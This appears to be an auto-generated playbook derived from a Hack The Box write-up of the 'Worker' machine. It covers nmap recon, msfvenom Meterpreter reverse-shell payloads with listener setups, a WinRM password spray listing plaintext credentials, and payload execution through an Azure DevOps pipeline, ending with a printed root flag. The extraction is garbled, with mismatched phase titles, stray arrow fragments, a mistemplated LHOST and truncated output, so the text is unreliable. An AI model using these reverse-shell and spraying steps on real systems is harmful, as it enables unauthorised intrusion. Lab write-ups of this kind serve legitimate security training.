# Worker - Write-up

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-BF49099264F9881A`
> Repository: Hackplayers/hackthebox-writeups
> Original path: machines/Worker/worker-HTB-WU-noraj.pdf
> Source: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Worker/worker-HTB-WU-noraj.pdf
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Public write-up for Worker - Write-up.

## Concept

Reproduce the documented solution for Worker - Write-up and recover the flag.

## Objective

Reproduce the documented solution for Worker - Write-up and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Let’s run a [nmap][nmap] scan to find port and services:
- 2021-01-31
- First, let’s generate an ASPX reverse shell:
- Start a listener:

## Tools

nmap, ffuf, file, git, docker, crackmapexec, evil-winrm

## Phases

### recon: Let’s run a [nmap][nmap] scan to find port and services:

, →

```bash
Nmap scan report for {target_ip}
Host is up (0.023s latency).
Not shown: 65532 filtered ports
PORT
STATE SERVICE VERSION
80/tcp
open http
Microsoft IIS httpd 10.0
| http-methods:
|
Supported Methods: OPTIONS TRACE GET HEAD POST
|_ Potentially risky methods: TRACE
|_http-server-header: Microsoft-IIS/10.0
|_http-title: IIS Windows Server
3690/tcp open svnserve Subversion
5985/tcp open http
Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```

**Expected:** # Nmap 7.80 scan initiated Tue Oct 20 20:33:43 2020 as: nmap -sSVC -p- -oA nmap_full -v
{target_ip}
...
Read data files from: /usr/bin/../share/nmap
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Tue Oct 20 20:35:39 2020 -- 1 IP address (1 host up) scanned in 115.81 seconds

### analysis: 2021-01-31

→ ,

**Expected:** $ cat /etc/hosts | grep worker
{target_ip} worker.htb devops.worker.htb alpha.worker.htb cartoon.worker.htb lens.worker.htb
solid-state.worker.htb spectral.worker.htb story.worker.htb

### exploitation: First, let’s generate an ASPX reverse shell:

, →

**Expected:** $ msfvenom -p windows/x64/meterpreter/reverse_tcp -a x64 --platform windows --encoder
generic/none LHOST={target_ip} LPORT=9999 -f aspx > noraj.aspx
...
Found 1 compatible encoders
Attempting to encode payload with 1 iterations of generic/none
generic/none succeeded with size 510 (iteration=0)
generic/none chosen with final size 510
Payload size: 510 bytes
Final size of aspx file: 3663 bytes

### analysis: Start a listener:

, →

**Expected:** msf5 exploit(multi/handler) > options
...
Module options (exploit/multi/handler):
...
Name Current Setting Required Description
---- --------------- -------- -----------
...
Payload options (windows/x64/meterpreter/reverse_tcp):
...
Name
Current Setting Required Description
----
--------------- -------- -----------
EXITFUNC process
yes
Exit technique (Accepted: '', seh, thread, process,
none)
...
LHOST
{target_ip}
yes
The listen address (an interface may be specified)
LPORT
9999
yes
The listen port

### analysis: –continue-on-success - continues authentication attempts even after successes

→ ,

**Expected:** $ cme winrm {target_ip} --no-bruteforce -u usernames.txt -p passwords.txt
--continue-on-success
...
WINRM
{target_ip}
5985
NONE
[*] None (name:{target_ip}) (domain:None)
WINRM
{target_ip}
5985
NONE
[*] http://{target_ip}:5985/wsman
WINRM
{target_ip}
5985
NONE
[-] None\nathen:wendel98
WINRM
{target_ip}
5985
NONE
[-] None\nichin:fqerfqerf
WINRM
{target_ip}
5985
NONE
[-] None\nichin:asifhiefh
WINRM
{target_ip}
5985
NONE
[-] None\noahip:player
WINRM
{target_ip}
5985
NONE
[-] None\nuahip:wkjdnw
WINRM
{target_ip}
5985
NONE
[-] None\oakhol:bxwdjhcue
WINRM
{target_ip}
5985
NONE
[-] None\owehol:supersecret
WINRM
{target_ip}
5985
NONE
[-] None\paihol:painfulcode
WINRM
{target_ip}
5985
NONE
[-] None\parhol:gitcommit
WINRM
{target_ip}
5985
NONE
[-] None\pathop:iliketomoveit
WINRM
{target_ip}
5985
NONE
[-] None\pauhor:nowayjose
WINRM
{target_ip}
5985
NONE
[-] None\payhos:icanjive
WINRM
{target_ip}
5985
NONE
[-] None\perhou:elvisisalive
WINRM
{target_ip}
5985
NONE
[-] None\peyhou:ineedvacation
WINRM
{target_ip}
5985
NONE
[-] None\phihou:pokemon
WINRM
{target_ip}
5985
NONE
[-] N

### exploitation: Let’s create a new reverse shell (an exe this time).

, →

**Expected:** $ msfvenom -p windows/x64/meterpreter/reverse_tcp -a x64 --platform windows --encoder
generic/none LHOST={target_ip} LPORT=9999 -f raw > noraj.exe
...
Found 1 compatible encoders
Attempting to encode payload with 1 iterations of generic/none
generic/none succeeded with size 510 (iteration=0)
generic/none chosen with final size 510
Payload size: 510 bytes

### analysis: Start a listener aagain:

, →

**Expected:** msf5 exploit(multi/handler) > options
...
Module options (exploit/multi/handler):
...
Name Current Setting Required Description
---- --------------- -------- -----------
...
Payload options (windows/x64/meterpreter/reverse_tcp):
...
Name
Current Setting Required Description
----
--------------- -------- -----------
EXITFUNC process
yes
Exit technique (Accepted: '', seh, thread, process,
none)
...
LHOST
{target_ip}
yes
The listen address (an interface may be specified)
LPORT
9999
yes
The listen port
...
Exploit target:

### exploitation: [evil-winrm][evil-winrm] allows us to upload a file:

, → , →

**Expected:** *Evil-WinRM* PS C:\Users\robisl\Downloads> upload
/home/noraj/CTF/HackTheBox/machines/Worker/noraj.exe
...
Info: Uploading /home/noraj/CTF/HackTheBox/machines/Worker/noraj.exe to
C:\Users\robisl\Downloads\noraj.exe
...
Data: 680 bytes of 680 bytes copied
...
Info: Upload successful!
...
*Evil-WinRM* PS C:\Users\robisl\Downloads> pwd
...
Path
----
C:\Users\robisl\Downloads

### analysis: When the pipeline ran I got an error:

, →

**Expected:** The pipeline is not valid. Could not find a pool with name Default. The pool does not exist or
has not been authorized for use.

### analysis: Here is the execution of the pipeline task “noraj”:

, → , → , →

**Expected:** ##[section]Starting: noraj
==============================================================================
Task
: Command line
Description : Run a command line script using Bash on Linux and macOS and cmd.exe on Windows
Version
: 2.151.1
Author
: Microsoft Corporation
Help
: https://docs.microsoft.com/azure/devops/pipelines/tasks/utility/command-line
==============================================================================
Generating script.
Script contents:
C:\Users\robisl\Downloads\noraj.exe
========================== Starting Command Output ===========================
##[command]"C:\Windows\system32\cmd.exe" /D /E:ON /V:OFF /S /C "CALL
"w:\agents\agent11\_work\_temp\31fb30ee-8d29-41e3-9ab0-529b331cef0e.cmd""
...
##[error]This version of C:\Users\robisl\Downloads\noraj.exe is not compatible with the
version of Windows you're running. Check your computer's system information and then
...
contact the software publisher.
...
##[error]Cmd.exe exited with code '1'.
##[section]Finishing: noraj

### exploitation: So I created a 32 bits reverse shell instead of a 64 bits one:

→ ,

**Expected:** $ msfvenom -p windows/meterpreter/reverse_tcp -a x86 --platform windows --encoder generic/none
LHOST={target_ip} LPORT=9999 -f raw > noraj.exe
...
Found 1 compatible encoders
Attempting to encode payload with 1 iterations of generic/none
generic/none succeeded with size 341 (iteration=0)
generic/none chosen with final size 341
Payload size: 341 bytes

### analysis: Here are the logs of our pipeline task build:

, →

**Expected:** ##[section]Starting: noraj
==============================================================================
Task
: Command line
Description : Run a command line script using Bash on Linux and macOS and cmd.exe on Windows
Version
: 2.151.1
Author
: Microsoft Corporation
Help
: https://docs.microsoft.com/azure/devops/pipelines/tasks/utility/command-line
==============================================================================
Generating script.
Script contents:
type C:\Users\Administrator\Desktop\root.txt
========================== Starting Command Output ===========================
##[command]"C:\Windows\system32\cmd.exe" /D /E:ON /V:OFF /S /C "CALL
"w:\agents\agent11\_work\_temp\d9359887-a4ac-49ad-9865-3e9b9024f109.cmd""
...
c8d6aeda24c4e17abcc72f26dedbe919
##[section]Finishing: noraj

## Source

- Repository: `Hackplayers/hackthebox-writeups`
- Path: `machines/Worker/worker-HTB-WU-noraj.pdf`
- Commit: `6c1bba2965dc180fdb7d2287ff8e48780c565aa4`
- URL: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Worker/worker-HTB-WU-noraj.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
